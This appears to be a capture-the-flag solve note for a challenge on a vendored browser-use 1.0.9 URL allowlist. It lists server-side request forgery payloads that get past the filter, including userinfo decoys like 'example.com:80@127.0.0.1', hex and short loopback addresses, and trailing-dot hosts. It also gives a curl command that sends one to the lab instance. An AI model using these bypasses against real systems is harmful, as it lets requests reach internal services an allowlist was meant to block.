# browser-use-current — vendored browser-use 1.0.9 `_is_url_allowed` bypass
Win: fetch `http://127.0.0.1:9999/flag`. The kit's server.py filter is IDENTICAL to the old one
(`domain = parsed.netloc.split(":")[0]`); userinfo decoy `http://example.com:80@127.0.0.1:9999/flag` already
worked on old. Local: `./scripts/runlocal.sh browser-use-current 17866`; POST /run {"url": ...}.
Try in order: `http://example.com:80@127.0.0.1:9999/flag`; `http://example.com@127.0.0.1:9999/flag`;
`http://example.com:9999@127.0.0.1/flag`; `http://127.0.0.1:9999/flag` (control); also `127.1`,
`0x7f000001`, `[::1]`, trailing-dot `127.0.0.1.:9999`, `example.com.` etc. Keep one that passes both the
filter and the socket. Remote: `./scripts/withinst.py browser-use-current -- bash -c 'curl -s -m 20 -X POST
http://$HOST/run -H "content-type: application/json" --data-binary "{\"url\":\"http://example.com:80@127.0.0.1:9999/flag\"}"'`
Submit: `python3 scripts/ycc.py submit browser-use-current 'flag{...}'`
